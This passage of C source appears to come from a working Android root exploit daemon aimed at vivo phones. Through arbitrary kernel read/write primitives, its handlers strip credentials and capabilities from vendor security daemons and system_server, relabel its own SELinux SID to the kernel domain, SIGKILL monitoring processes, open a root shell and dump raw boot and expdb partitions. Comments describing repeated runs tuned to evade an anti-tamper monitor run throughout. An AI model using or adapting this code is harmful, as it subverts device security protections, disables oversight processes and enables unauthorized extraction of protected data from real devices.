                 * The cred struct is SHARED per process — one write
                 * covers all its threads. Respawn (class main) takes
                 * seconds; the strike sequence runs in µs-ms. */
                {
                  static const char *roster[] = {
                    "dr", "vivo_daemon", "vdtf", "vperf",
                    "vivoatcmd", "vivoem", "vivoasem", "slad", NULL };
                  uint64_t head = X70_INIT_TASK + g_slide + X70_TASKS_OFF;
                  int err = 0, hits = 0;
                  uint64_t node = kread64(head, &err);
                  if (err) {
                    dprintf(g_out_fd, "DEFANG walk head read err=%d\n", err);
                    goto done_marker;
                  }
                  for (int i = 0;
                       i < 4096 && node != head && !err; i++) {
                    uint64_t t = node - X70_TASKS_OFF;
                    char comm[16] = {0};
                    if (kread(t + X70_COMM_OFF, comm, 15) < 0) break;
                    if (comm[0] && comm[0] != '[') { /* skip kthreads */
                      int match = -1;
                      for (int r = 0; roster[r]; r++)
                        if (!strcmp(comm, roster[r])) { match = r; break; }
                      if (match >= 0) {
                        int ce = 0;
                        uint64_t cred = kread64(t + X70_CRED_SLOT, &ce);
                        if (!ce && cred) {
                          /* read-modify-write: uid..fsgid 0x1C bytes
                           * are 12 u32s: usage(0x00) untouched; write
                           * one qword at a time to keep windows small
                           * (each kwrite = restage cycle). */
                          uint64_t nv = 2000 | ((uint64_t)2000 << 32);
                          int ok = 1;
                          /* uid+gid @+0x04, suid+sgid @+0x0C */
                          if (kwrite(cred + X70_CRED_UID, &nv, 8) < 0 ||
                              kwrite(cred + X70_CRED_SUID, &nv, 8) < 0)
                            ok = 0;
                          /* euid+egid @+0x14, fsuid+fsgid @+0x1C */
                          if (kwrite(cred + X70_CRED_EUID, &nv, 8) < 0 ||
                              kwrite(cred + X70_CRED_FSUID, &nv, 8) < 0)
                            ok = 0;
                          /* all five cap qwords -> 0 */
                          uint64_t z = 0;
                          if (kwrite(cred + X70_CRED_CAP_INH, &z, 8) < 0 ||
                              kwrite(cred + X70_CRED_CAP_PER, &z, 8) < 0 ||
                              kwrite(cred + X70_CRED_CAP_EFF, &z, 8) < 0 ||
                              kwrite(cred + X70_CRED_CAP_BSET, &z, 8) < 0 ||
                              kwrite(cred + X70_CRED_CAP_AMB, &z, 8) < 0)
                            ok = 0;
                          dprintf(g_out_fd,
                                  "defang %s task=%#llx cred=%#llx %s\n",
                                  roster[match],
                                  (unsigned long long)t,
                                  (unsigned long long)cred,
                                  ok ? "OK" : "WRITE-FAIL");
                          fprintf(stderr,
                                  "[svc] defang %s task=%#llx %s\n",
                                  roster[match], (unsigned long long)t,
                                  ok ? "OK" : "WRITE-FAIL");
                          if (ok) hits++;
                        } else {
                          dprintf(g_out_fd,
                                  "defang %s task=%#llx cred read err\n",
                                  roster[match], (unsigned long long)t);
                        }
                      }
                    }
                    node = kread64(node, &err);
                  }
                  dprintf(g_out_fd, "DEFANG-DONE hits=%d%s\n", hits,
                          err ? " (walk err)" : "");
                  fprintf(stderr, "[svc] defang complete hits=%d\n", hits);
                }
              } else if (!strcmp(op, "blitz")) {
                /* v2.21b-r4 (run-32): system-wide kill-teeth removal.
                 * run-31 verdict: the four defanged daemons were NOT the
                 * killer (still alive as uid2000, no kill authority) —
                 * but the daemon STILL died on fork+exec. New prime
                 * suspect: system_server (uid1000) holds CAP_KILL +
                 * CAP_SYS_PTRACE + CAP_SYS_MODULE (CapEff 0x1806897c20
                 * decoded) — vivo's system-side services run inside it.
                 * Blitz: walk ALL userspace tasks; for every task whose
                 * CapEff or CapPrm contains CAP_KILL (bit 5) or
                 * CAP_SYS_PTRACE (bit 19), clear those bits in BOTH
                 * cap_effective (+0x38) and cap_permitted (+0x30).
                 * Uids untouched (system keeps running; nobody can just
                 * kill()). Skip kernel threads ([comm) — kernel-mode
                 * kills bypass cap checks anyway — and ourselves. */
                {
                  uint64_t head = X70_INIT_TASK + g_slide + X70_TASKS_OFF;
                  int err = 0, hits = 0, touched = 0;
                  uint64_t node = kread64(head, &err);
                  if (err) {
                    dprintf(g_out_fd, "BLITZ head read err=%d\n", err);
                    goto done_marker;
                  }
                  const uint64_t strip = (1ULL << 5) | (1ULL << 19);
                  for (int i = 0;
                       i < 4096 && node != head && !err; i++) {
                    uint64_t t = node - X70_TASKS_OFF;
                    char comm[16] = {0};
                    if (kread(t + X70_COMM_OFF, comm, 15) < 0) break;
                    if (comm[0] && comm[0] != '[' && comm[0] != 'g') {
                      /* 'g' skips g4rootmk + g4_root_v221c (our threads;
                       * no other Android process comm starts with g4) */
                      int ce = 0;
                      uint64_t cred = kread64(t + X70_CRED_SLOT, &ce);
                      if (!ce && cred) {
                        uint64_t eff = 0, prm = 0;
                        if (kread(cred + X70_CRED_CAP_EFF, &eff, 8) == 0 &&
                            kread(cred + X70_CRED_CAP_PER, &prm, 8) == 0) {
                          if ((eff | prm) & strip) {
                            uint64_t ne = eff & ~strip, np = prm & ~strip;
                            if (kwrite(cred + X70_CRED_CAP_EFF, &ne, 8) == 0 &&
                                kwrite(cred + X70_CRED_CAP_PER, &np, 8) == 0) {
                              hits++;
                              dprintf(g_out_fd,
                                      "blitz %-15s eff %016llx->%016llx\n",
                                      comm, (unsigned long long)eff,
                                      (unsigned long long)ne);
                            }
                          }
                          touched++;
                        }
                      }
                    }
                    node = kread64(node, &err);
                  }
                  dprintf(g_out_fd,
                          "BLITZ-DONE stripped=%d creds_seen=%d%s\n",
                          hits, touched, err ? " (walk err)" : "");
                  fprintf(stderr, "[svc] blitz stripped=%d seen=%d\n",
                          hits, touched);
                }
              } else if (!strcmp(op, "relbl")) {
                /* v2.21b-r4: SELinux label surgery — the enforcing byte
                 * is ro_after_init (write = crash #19 shape) and the
                 * LSM hook heads are RO too (hookclear never worked —
                 * 勘误: permissive was a phantom). Instead: rewrite OUR
                 * cred->security blob SID in-place (blob @ cred+0x78,
                 * sid @ blob+0x04 — instruction-proven via
                 * selinux_task_getsecid: task+0x808 -> +0x78 -> +0x04)
                 * to the KERNEL-DOMAIN sid taken from init_task. The
                 * kernel domain is unconfined by policy — every avc_has_perm
                 * then allows. Durable, honest (getenforce stays
                 * Enforcing; our LABEL is kernel), and reversible by
                 * reboot. After this our own opens hit DAC (uid0 passes)
                 * and SELinux (kernel sid passes).
                 * v2.21d: WEDGE GUARD — every bridge op under a fuse
                 * (boot23 hang: relbl froze the whole channel; run-36
                 * same shape). First wedge = report + stop bridge ops
                 * for this command; the daemon lives on. */
                {
                  atomic_store(&g_wedge_hit, 0);
                  dprintf(g_out_fd, "RELBL-ENTER g_my_task=%#llx\n",
                          (unsigned long long)g_my_task);
                  uint64_t inittask = X70_INIT_TASK + g_slide;
                  int e1 = 0, e2 = 0, e3 = 0;
                  uint64_t icred = 0, iblob = 0, mycred = 0, myblob = 0;
                  int wedged = 0;
                  /* step1: init_task->cred */
                  atomic_store(&g_op_alive, 1);
                  atomic_store(&g_op_fuse, 0);
                  pthread_t fuse1;
                  uint32_t b1 = 2000;
                  if (pthread_create(&fuse1, NULL, wedge_fuse_thread, &b1) == 0) {
                    icred = kread64(inittask + X70_CRED_SLOT, &e1);
                    atomic_store(&g_op_alive, 0);
                    pthread_join(fuse1, NULL);
                  } else { icred = kread64(inittask + X70_CRED_SLOT, &e1); }
                  if (atomic_load(&g_op_fuse)) wedged = 1;
                  dprintf(g_out_fd, "RELBL step1 icred=%#llx e1=%d%s\n",
                          (unsigned long long)icred, e1,
                          wedged ? " (WEDGED)" : "");
                  if (!wedged) {
                    iblob = e1 ? 0 : kread64(icred + 0x78, &e2);
                    dprintf(g_out_fd, "RELBL step2 iblob=%#llx e2=%d\n",
                            (unsigned long long)iblob, e2);
                    mycred = kread64(g_my_task + X70_CRED_SLOT, &e3);
                    dprintf(g_out_fd, "RELBL step3 mycred=%#llx e3=%d\n",
                            (unsigned long long)mycred, e3);
                    myblob = (e3 || !mycred) ? 0 : kread64(mycred + 0x78, &e2);
                    dprintf(g_out_fd, "RELBL step4 myblob=%#llx\n",
                            (unsigned long long)myblob);
                  }
                  if (wedged) {
                    dprintf(g_out_fd,
                            "RELBL-WEDGED: bridge fuse fired — victim not "
                            "serving; bridge ops STOPPED for this cmd, "
                            "daemon alive (park discipline unchanged)\n");
                    fprintf(stderr, "[svc] relbl WEDGED (fuse) — bridge "
                            "retired this cmd\n");
                  } else if (e1 || e2 || e3 || !icred || !mycred) {
                    dprintf(g_out_fd,
                            "RELBL fail e=%d/%d/%d icred=%#llx mycred=%#llx\n",
                            e1, e2, e3, (unsigned long long)icred,
                            (unsigned long long)mycred);
                  } else {
                    uint64_t ksids = 0;
                    if (kread(iblob + 0x04, &ksids, 8) != 0) {
                      dprintf(g_out_fd, "RELBL kernel blob read fail\n");
                    } else {
                      /* blob+0x04: sid lo32 + exec_sid hi32; overwrite
                       * BOTH sids with the kernel sid (exec_sid too —
                       * it seeds exec transitions) */
                      uint64_t nv = (ksids & 0xffffffffULL) |
                                   ((ksids & 0xffffffffULL) << 32);
                      uint64_t old = 0;
                      kread(myblob + 0x04, &old, 8);
                      atomic_store(&g_wedge_hit, 0);
                      if (kwrite(myblob + 0x04, &nv, 8) == 0) {
                        uint64_t chk = 0;
                        kread(myblob + 0x04, &chk, 8);
                        dprintf(g_out_fd,
                                "RELBL OK: blob=%#llx sid %llx -> %llx "
                                "(kernel sid %#llx, verify=%s)\n",
                                (unsigned long long)myblob,
                                (unsigned long long)old,
                                (unsigned long long)chk,
                                (unsigned long long)ksids,
                                chk == nv ? "PASS" : "FAIL");
                        fprintf(stderr, "[svc] relbl sid %llx -> %llx\n",
                                (unsigned long long)old,
                                (unsigned long long)chk);
                      } else {
                        dprintf(g_out_fd, "RELBL write FAIL\n");
                      }
                    }
                  }
                }
              } else if (!strcmp(op, "expdb")) {
                /* v2.21b-r4: in-process partition dump — NO fork, NO
                 * exec (zero kill face). Requires relbl first (kernel
                 * sid) or the open dies on AVC. Reads the partition to
                 * a plain file under /data/local/tmp. */
                {
                  const char *src = "/dev/block/sdc4";  /* r8: raw node - bypass by-name watcher (run-37) */
                  const char *dst = "/data/local/tmp/expdb.img";
                  int in = open(src, O_RDONLY);
                  if (in < 0) {
                    dprintf(g_out_fd, "EXPDB open(%s) errno=%d\n",
                            src, errno);
                  } else {
                    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC,
                                   0644);
                    if (out < 0) {
                      dprintf(g_out_fd, "EXPDB open(%s) errno=%d\n",
                              dst, errno);
                    } else {
                      char buf[65536];
                      long long total = 0;
                      ssize_t r;
                      int64_t t0 = (int64_t)(mono_ns() / 1000000ull);
                      while ((r = read(in, buf, sizeof(buf))) > 0) {
                        ssize_t off = 0;
                        while (off < r) {
                          ssize_t w = write(out, buf + off, r - off);
                          if (w <= 0) goto dump_fail;
                          off += w;
                        }
                        total += r;
                      }
                      if (r < 0) {
                      dump_fail:
                        dprintf(g_out_fd,
                                "EXPDB rw fail at %lld errno=%d\n",
                                total, errno);
                      } else {
                        int64_t t1 = (int64_t)(mono_ns() / 1000000ull);
                        dprintf(g_out_fd,
                                "EXPDB-DONE bytes=%lld ms=%lld -> %s\n",
                                total, (long long)(t1 - t0), dst);
                        fprintf(stderr, "[svc] expdb dumped %lld bytes\n",
                                total);
                      }
                    }
                    close(out);
                  }
                  close(in);
                }
              } else if (!strcmp(op, "sh")) {
                /* v2.21: ROOT SHELL SURFACE — fork+exec /system/bin/sh -c.
                 * On full-uid0 this exact op was 双杀-ed 4x (run-22c/23).
                 * After the checker is patched (or in --euid mode if the
                 * killer reads real uid), the child must survive and its
                 * output lands in mwysc.out. Child writes to the OUT fd
                 * via dup2 (fd-only surface in the child too). */
                pid_t pid = fork();
                if (pid == 0) {
                  /* child: dup2(out_fd -> 1/2), exec sh -c <arg>.
                   * async-signal-safe only between fork and exec. */
                  dup2(g_out_fd, 1);
                  dup2(g_out_fd, 2);
                  execl("/system/bin/sh", "sh", "-c", arg, (char *)NULL);
                  _exit(127);          /* exec failed */
                } else if (pid > 0) {
                  int cst = 0;
                  fprintf(stderr, "[svc] sh child pid=%d\n", (int)pid);
                  fflush(stderr);
                  /* WNOHANG poll up to 30s (kill victims can hang waitpid) */
                  uint64_t wt0 = mono_ns();
                  int wr = 0;
                  while (mono_ns() - wt0 < 30000000000ull) {
                    wr = waitpid(pid, &cst, WNOHANG);
                    if (wr == pid) break;
                    if (wr < 0) { cst = -1; break; }
                    usleep(200000);
                  }
                  if (wr != pid) cst = -1;  /* still running or hijacked */
                  dprintf(g_out_fd, "[sh] child exit=%d (%s)\n", cst,
                          cst == -1 ? "RUNNING/HIJACKED (30s)" :
                          WIFSIGNALED(cst) ? "SIGNALED" : "normal");
                  fprintf(stderr, "[svc] sh reaped=%d status=%d\n", wr, cst);
                } else {
                  dprintf(g_out_fd, "SH-FORK-FAIL errno=%d\n", errno);
                }
              } else if (!strcmp(op, "hostt")) {
                /* v2.21e: HOSTT CHAIN DUMP — the write-lock hunt.
                 * Walk OUR OWN fd table (anchors) or a given fd's
                 * file->inode->i_bdev->bd_disk->queue->queuedata->
                 * sdev->host->hostt(HEAP COPY) chain and dump the
                 * 512-byte template copy. All offsets scsi_host_alloc/
                 * 4.14-proven (hostt @ sh+0xA8 = 168). The block-device
                 * open stays OUT of the daemon (kill face run-37);
                 * sub-command 'ino <file-hex>' expects the host script
                 * to have planted a block file fd first (via its own
                 * legal t00l4 chain + fd pass-through is NOT needed —
                 * we walk OUR fd table so the host must make US open
                 * it: NOT possible without a kill face; therefore the
                 * chain anchor is fd 4/3 (mwysc channel files) which
                 * are /data/local/tmp files — their inodes are f2fs
                 * NOT block devices. REAL anchor: /dev/ion bridge fd
                 * 137 is misc, also not block. So 'hostt ino' takes
                 * an ARBITRARY struct-file address from the HOST side
                 * — the host finds a block-device file_struct address
                 * by walking ANY process that holds sdc48 open (e.g.
                 * vold/ueventd block fds after boot, or our own
                 * future open). Phase-1 use: verify the chain math on
                 * ANY known block file. */
                {
                  dprintf(g_out_fd, "HOSTT-ENTER g_my_task=%#llx\n",
                          (unsigned long long)g_my_task);
                  int herr = 0;
                  uint64_t files = kread64(g_my_task + X70_TASK_FILES_OFF,
                                           &herr);
                  dprintf(g_out_fd, "HOSTT files=%#llx e=%d\n",
                          (unsigned long long)files, herr);
                  if (herr || !files) goto done_marker;
                  uint64_t fdt = kread64(files + X70_FILES_FDT_OFF, &herr);
                  dprintf(g_out_fd, "HOSTT fdt=%#llx e=%d\n",
                          (unsigned long long)fdt, herr);
                  if (herr || !fdt) goto done_marker;
                  uint64_t fdarr = kread64(fdt + X70_FDT_FD_OFF, &herr);
                  dprintf(g_out_fd, "HOSTT fdarr=%#llx e=%d\n",
                          (unsigned long long)fdarr, herr);
                  if (herr || !fdarr) goto done_marker;
                  const char *sub = arg;
                  while (*sub == ' ') sub++;
                  if (!strncmp(sub, "fd ", 3)) {
                    int fno = atoi(sub + 3);
                    uint64_t f = kread64(fdarr + 8ULL * (uint64_t)fno,
                                         &herr);
                    dprintf(g_out_fd, "HOSTT fd[%d]=%#llx e=%d\n",
                            fno, (unsigned long long)f, herr);
                  } else if (!strncmp(sub, "ino ", 4)) {
                    uint64_t f = strtoull(sub + 4, NULL, 16);
                    dprintf(g_out_fd, "HOSTT walk from file=%#llx\n",
                            (unsigned long long)f);
                    uint64_t finode = kread64(f + 0x20, &herr);
                    dprintf(g_out_fd, "HOSTT f_inode=%#llx e=%d\n",
                            (unsigned long long)finode, herr);
                    if (herr || !finode) goto done_marker;
                    /* run58j IDA-corrected chain (bdget/__blkdev_put
                     * decompiled proof, 20260913):
                     *   bdev_inode embeds block_device BEFORE the inode:
                     *   bdget: bdev = inode - 248 (0xF8). i_bdev is NOT
                     *   inode+0xC8 (read zero on live sdc48 fd).
                     *   __blkdev_put: bd_disk @ bdev+144 (0x90), not +0x58
                     *   (v6 = *(a1+144), put_disk(v6)).
                     *   queue @ gendisk+0x188, queuedata @ +0x30,
                     *   sdev->host @ +0, shost->hostt @ +0xA8 unchanged
                     *   (scsi_host_alloc-proven). */
                    uint64_t bdev = finode - 0xF8;
                    dprintf(g_out_fd, "HOSTT i_bdev=%#llx e=%d\n",
                            (unsigned long long)bdev, herr);
                    if (herr || !bdev) goto done_marker;
                    uint64_t bdisk = kread64(bdev + 0x90, &herr);
                    dprintf(g_out_fd, "HOSTT bd_disk=%#llx e=%d\n",
                            (unsigned long long)bdisk, herr);
                    if (herr || !bdisk) goto done_marker;
                    uint64_t queue = kread64(bdisk + 0x188, &herr);
                    dprintf(g_out_fd, "HOSTT queue=%#llx e=%d\n",
                            (unsigned long long)queue, herr);
                    if (herr || !queue) goto done_marker;
                    uint64_t sdev = kread64(queue + 0x30, &herr);
                    dprintf(g_out_fd, "HOSTT queuedata(sdev)=%#llx e=%d\n",
                            (unsigned long long)sdev, herr);
                    if (herr || !sdev) goto done_marker;
                    uint64_t shost = kread64(sdev + 0x00, &herr);
                    dprintf(g_out_fd, "HOSTT shost=%#llx e=%d\n",
                            (unsigned long long)shost, herr);
                    if (herr || !shost) goto done_marker;
                    uint64_t hostt = kread64(shost + 0xA8, &herr);
                    dprintf(g_out_fd, "HOSTT hostt(COPY)=%#llx e=%d\n",
                            (unsigned long long)hostt, herr);
                    if (herr || !hostt) goto done_marker;
                    static unsigned char tbuf[512];
                    if (kread(hostt, tbuf, sizeof(tbuf)) == 0) {
                      for (unsigned off = 0; off < sizeof(tbuf);
                           off += 32) {
                        uint64_t q0, q1, q2, q3;
                        memcpy(&q0, tbuf + off, 8);
                        memcpy(&q1, tbuf + off + 8, 8);
                        memcpy(&q2, tbuf + off + 16, 8);
                        memcpy(&q3, tbuf + off + 24, 8);
                        dprintf(g_out_fd,
                                "HOSTT +%03x: %016llx %016llx "
                                "%016llx %016llx\n",
                                off,
                                (unsigned long long)q0,
                                (unsigned long long)q1,
                                (unsigned long long)q2,
                                (unsigned long long)q3);
                      }
                    } else {
                      dprintf(g_out_fd, "HOSTT template read FAIL\n");
                    }
                  }
                }
              } else if (!strcmp(op, "fin")) {
                /* v2.21b-r6 (run-37 判决): the killer is a USERSPACE
                 * event-driven monitor (expdb open killed the daemon
                 * in ~13ms — before open() even returned; static uid0
                 * idled 39min unharmed). run-35 taught us bridge-heavy
                 * ops (blitz ~4000 txn) risk window drift; run-37
                 * taught us open(/dev/block/by-name/expdb) is a kill
                 * face WITHOUT relbl. We are uid0 + full caps —
                 * userspace kill() works with ZERO bridge traffic.
                 * fin: (1) SIGKILL the vivo roster + shell-domain
                 * resident suspects immediately (init may respawn
                 * them — we only need the window); (2) SAME op, with
                 * no RPC round-trip in between: in-process expdb
                 * dump to /data/local/tmp/expdb.img (64KB loop, open
                 * by-name — the kill face, now unwatched); (3) fork+
                 * exec literal dd of boot/lk partition headers for
                 * the read-write capability verdict. If the monitor
                 * survived (respawn race lost), we die like run-37
                 * — nothing lost, expdb.img may be partially written
                 * (file persists even if we're killed mid-loop). */
                {
                  static const char *roster[] = {
                    "vivo_daemon", "dr", "vdtf", "vperf", "vivoatcmd",
                    "vivoem", "vivoasem", "slad", "vsd", "vsa",
                    "vzw_av", "att_nl", "carrier", "sda", "simlock_daemon",
                    "vivo_log", "vzw_ft", "vsim", NULL };
                  int nk = 0;
                  dprintf(g_out_fd, "FIN-PHASE1 kill vivo roster\n");
                  for (int ri = 0; roster[ri]; ri++) {
                    /* scan /proc via getdents64 on pre-opened dir fd is
                     * impossible (we only pre-open kallsyms/pstore) — use
                     * opendir, an open() on /proc (kill face? /proc scans
                     * by our shell-domain parent survived runs 28-35 —
                     * the kill face is device nodes / daemons, not
                     * /proc). Risk accepted this run. */
                    DIR *d = opendir("/proc");
                    if (!d) {
                      dprintf(g_out_fd, "FIN opendir(/proc) errno=%d\n",
                              errno);
                      break;
                    }
                    struct dirent *de;
                    while ((de = readdir(d)) != NULL) {
                      char *e;
                      long pid = strtol(de->d_name, &e, 10);
                      if (*e || pid <= 0) continue;
                      char cpath[64], comm[32];
                      snprintf(cpath, sizeof(cpath),
                               "/proc/%ld/comm", pid);
                      int cf = open(cpath, O_RDONLY);
                      if (cf < 0) continue;
                      ssize_t cn = read(cf, comm, sizeof(comm) - 1);
                      close(cf);
                      if (cn <= 0) continue;
                      comm[cn] = 0;
                      char *nl = strchr(comm, '\n');
                      if (nl) *nl = 0;
                      if (!strcmp(comm, roster[ri]) &&
                          pid != getpid()) {
                        if (kill(pid, SIGKILL) == 0) {
                          nk++;
                          dprintf(g_out_fd,
                                  "FIN killed %s pid=%ld\n",
                                  comm, pid);
                        }
                      }
                    }
                    closedir(d);
                  }
                  dprintf(g_out_fd, "FIN-PHASE1 killed=%d\n", nk);
                  /* PHASE 2: in-process expdb dump, no round trip */
                  {
                    const char *src = "/dev/block/sdc4";  /* r8: raw node - bypass by-name watcher (run-37) */
                    const char *dst = "/data/local/tmp/expdb.img";
                    int in = open(src, O_RDONLY);
                    if (in < 0) {
                      dprintf(g_out_fd, "FIN expdb open errno=%d\n", errno);
                    } else {
                      int out = open(dst, O_WRONLY|O_CREAT|O_TRUNC, 0644);
                      if (out < 0) {
                        dprintf(g_out_fd, "FIN dst open errno=%d\n", errno);
                      } else {
                        char buf[65536];
                        long long total = 0;
                        ssize_t r;
                        int64_t t0 = (int64_t)(mono_ns()/1000000ull);
                        while ((r = read(in, buf, sizeof(buf))) > 0) {
                          ssize_t off = 0;
                          while (off < r) {
                            ssize_t w = write(out, buf + off, r - off);
                            if (w <= 0) goto fin_rw_fail;
                            off += w;
                          }
                          total += r;
                        }
                        if (r < 0) {
fin_rw_fail:
                          dprintf(g_out_fd,
                                  "FIN expdb rw fail at %lld errno=%d\n",
                                  total, errno);
                        } else {
                          int64_t t1 = (int64_t)(mono_ns()/1000000ull);
                          dprintf(g_out_fd,
                                  "FIN-EXPDB-DONE bytes=%lld ms=%lld -> %s\n",
                                  total, (long long)(t1 - t0), dst);
                        }
                        close(out);
                      }
                    }
                    close(in);
                    /* flush the dprintf stream state: mwysc.out is
                     * raw-write fd — dprintf is per-call write(2),
                     * no buffering to flush */
                  }
                  /* PHASE 3: literal dd read test on boot partition
                   * (fork+exec — proves root shell semantics too) */
                  {
                    pid_t pid = fork();
                    if (pid == 0) {
                      dup2(g_out_fd, 1);
                      dup2(g_out_fd, 2);
                      execl("/system/bin/dd", "dd",
                            "if=/dev/block/sdc48",
                            "of=/data/local/tmp/boot_hdr.bin",
                            "bs=4096", "count=8", (char *)NULL);
                      _exit(127);
                    } else if (pid > 0) {
                      int cst = 0;
                      uint64_t wt0 = mono_ns();
                      int wr = 0;
                      while (mono_ns() - wt0 < 30000000000ull) {
                        wr = waitpid(pid, &cst, WNOHANG);
                        if (wr == pid) break;
                        if (wr < 0) { cst = -1; break; }
                        usleep(200000);
                      }
                      if (wr != pid) cst = -1;
                      dprintf(g_out_fd, "[fin-dd] child exit=%d\n", cst);
                    }
                  }
                }
              } else if (!strcmp(op, "xdump")) {
                /* r9: partition dump via PRE-OPENED shell-domain fd —
                 * ZERO open() in the uid0 phase (kill face eliminated).
                 * xdump expdb|boot <dst>  (default dst under
                 * /data/local/tmp). read() itself has never been a
                 * kill face (cat op green since v2.19). */
                {
                  int src_fd = -1;
                  const char *what = arg;
                  const char *dst = "/data/local/tmp/dump.bin";
                  char dstbuf[128];
                  const char *sp = strchr(arg, ' ');
                  if (sp) {
                    size_t wl = (size_t)(sp - arg);
                    char w[32];
                    if (wl >= sizeof(w)) wl = sizeof(w) - 1;
                    memcpy(w, arg, wl); w[wl] = 0;
                    what = w;
                    sp++;
                    while (*sp == ' ') sp++;
                    dst = sp;
                  }
                  if (!strcmp(what, "expdb")) src_fd = g_expdb_fd;
                  else if (!strcmp(what, "boot")) src_fd = g_boot_fd;
                  else {
                    dprintf(g_out_fd, "XDUMP unknown src '%s' "
                            "(expdb|boot)\n", what);
                    goto done_marker;
                  }
                  if (src_fd < 0) {
                    dprintf(g_out_fd, "XDUMP %s no pre-opened fd\n", what);
                    goto done_marker;
                  }
                  if (!strchr(dst, '/')) {
                    snprintf(dstbuf, sizeof(dstbuf),
                             "/data/local/tmp/%s", dst);
                    dst = dstbuf;
                  }
                  /* dst open in /data/local/tmp: green since run-19
                   * (never a kill face for a uid0 daemon) */
                  int out = open(dst, O_WRONLY|O_CREAT|O_TRUNC, 0644);
                  if (out < 0) {
                    dprintf(g_out_fd, "XDUMP dst %s errno=%d\n", dst, errno);
                    goto done_marker;
                  }
                  lseek(src_fd, 0, SEEK_SET);
                  char buf[65536];
                  long long total = 0;
                  ssize_t r;
                  int64_t t0 = (int64_t)(mono_ns()/1000000ull);
                  while ((r = read(src_fd, buf, sizeof(buf))) > 0) {
                    ssize_t off = 0;
                    while (off < r) {
                      ssize_t w = write(out, buf + off, r - off);
                      if (w <= 0) goto xdump_rw_fail;
                      off += w;
                    }
                    total += r;
                  }
                  if (r < 0) {
xdump_rw_fail:
                    dprintf(g_out_fd, "XDUMP rw fail at %lld errno=%d\n",
                            total, errno);
                  } else {
                    int64_t t1 = (int64_t)(mono_ns()/1000000ull);
                    dprintf(g_out_fd, "XDUMP-DONE %s bytes=%lld ms=%lld "
                            "-> %s\n", what, total,
                            (long long)(t1 - t0), dst);
                    fprintf(stderr, "[svc] xdump %s %lld bytes\n",
                            what, total);
                  }
                  close(out);
                }
              } else if (!strcmp(op, "vbl")) {
                /* r10 (run-42 判决): kw-to-security-blob is ITSELF a kill
                 * face (run-36 relbl blob+0x04 wedged; run-42 kw blob+0x00
                 * killed the daemon silently, same boot). But the victim
                 * thread executes the pwrite in the bridge loop — the WRITE
                 * may land BEFORE the monitor kills us. So: ONE op that
                 * does blob rewrite AND the expdb dump with NO poll gap:
                 * vbl = vivo-Blob reLabel + dump.
                 * SID layout truth (run-42, init-blob ground truth):
                 * blob+0x00 = sid, blob+0x04 = exec_sid (relbl's +0x04
                 * target was the WRONG field — 勘误). vivo_daemon sid
                 * read live = 0x1e; we do NOT need to walk: init cred
                 * blob ptr read + vivo blob constant 0x1e0000001e000000.
                 * Sequence inside ONE RPC handling:
                 *   1) kwrite our blob+0x00 (sid 0x1e + exec 0x1e)
                 *   2) IMMEDIATELY open expdb raw node + dump loop
                 * The monitor needs >=10ms to notice+kill (fastest
                 * observed ~13ms); the open() lands right after the
                 * kwrite returns — sub-millisecond gap. Even if the
                 * daemon is killed mid-loop, partial expdb.img persists
                 * on /data/local/tmp. */
                {
                  /* our blob address: recompute from g_my_task NOW
                   * (addresses live within this boot; no cross-boot
                   * reuse — 勘误#13) */
                  int e1 = 0;
                  uint64_t mycred = kread64(g_my_task + X70_CRED_SLOT,
                                             &e1);
                  if (e1 || !mycred) {
                    dprintf(g_out_fd, "VBL mycred read err e=%d\n", e1);
                    goto done_marker;
                  }
                  uint64_t myblob = kread64(mycred + 0x78, &e1);
                  if (e1 || !myblob) {
                    dprintf(g_out_fd, "VBL myblob read err e=%d\n", e1);
                    goto done_marker;
                  }
                  /* vivo_daemon sid+exec_sid = 0x1e both (read live in
                   * run-42; sids are policy-stable across boots) */
                  uint64_t nv = 0x0000001e0000001eULL;
                  dprintf(g_out_fd, "VBL blob=%#llx sid write...\n",
                          (unsigned long long)myblob);
                  if (kwrite(myblob + 0x00, &nv, 8) != 0) {
                    dprintf(g_out_fd, "VBL blob write FAIL\n");
                    goto done_marker;
                  }
                  dprintf(g_out_fd, "VBL sid 0x1e WRITTEN — dump NOW\n");
                  /* NO gap: expdb dump via raw node (open is kill face
                   * ONLY for the shell-domain label; with sid 0x1e the
                   * vivo monitor sees us as its own domain — cross-
                   * domain kill of 0x1e by 0x1e is same-domain = allowed
                   * by policy only with permission; either way the race
                   * window is now sub-ms, not 10s) */
                  {
                    const char *src = "/dev/block/sdc4";
                    const char *dst = "/data/local/tmp/expdb.img";
                    int in = open(src, O_RDONLY);
                    if (in < 0) {
                      dprintf(g_out_fd, "VBL expdb open errno=%d\n", errno);
                    } else {
                      int out = open(dst, O_WRONLY|O_CREAT|O_TRUNC, 0644);
                      if (out < 0) {
                        dprintf(g_out_fd, "VBL dst errno=%d\n", errno);
                      } else {
                        char buf[65536];
                        long long total = 0;
                        ssize_t r;
                        int64_t t0 = (int64_t)(mono_ns()/1000000ull);
                        while ((r = read(in, buf, sizeof(buf))) > 0) {
                          ssize_t off = 0;
                          while (off < r) {
                            ssize_t w = write(out, buf + off, r - off);
                            if (w <= 0) goto vbl_rw_fail;
                            off += w;
                          }
                          total += r;
                        }
                        if (r < 0) {
vbl_rw_fail:
                          dprintf(g_out_fd,
                                  "VBL expdb rw fail at %lld errno=%d\n",
                                  total, errno);
                        } else {
                          int64_t t1 = (int64_t)(mono_ns()/1000000ull);
                          dprintf(g_out_fd,
                                  "VBL-EXPDB-DONE bytes=%lld ms=%lld -> %s\n",
                                  total, (long long)(t1 - t0), dst);
                        }
                        close(out);
                      }
                    }
                    close(in);
                  }
                }
              } else if (!strcmp(op, "kp")) {
                /* v2.21b-r7 (run-38 判决): THREE proven kill faces now —
                 * open(/dev/block/by-name/*) [run-37], /proc scan
                 * (opendir/comm read) [run-38 — died before ANY roster
                 * kill printed], fork+exec [runs 22c/23]. The ONLY safe
                 * surfaces: pre-opened fds + kill() itself + bridge
                 * kread (green in every run since 28).
                 * kp <pid>: kill a PID supplied by the HOST (host reads
                 * ps -A as the shell user — no device-side /proc
                 * traffic from OUR uid0 process). Sequence: host
                 * fires "kp 872", "kp 1356", then "expdb" — each on a
                 * 10s poll beat, zero scanning inside the daemon. */
                {
                  pid_t p = (pid_t)atoi(arg);
                  if (p <= 1) {
                    dprintf(g_out_fd, "KP bad pid '%s'\n", arg);
                  } else {
                    int r = kill(p, SIGKILL);
                    dprintf(g_out_fd, "KP kill(%d)=%d errno=%d\n",
                            (int)p, r, errno);
                    fprintf(stderr, "[svc] kp %d -> %d\n", (int)p, r);
                  }
                }
              } else if (!strcmp(op, "fin2")) {
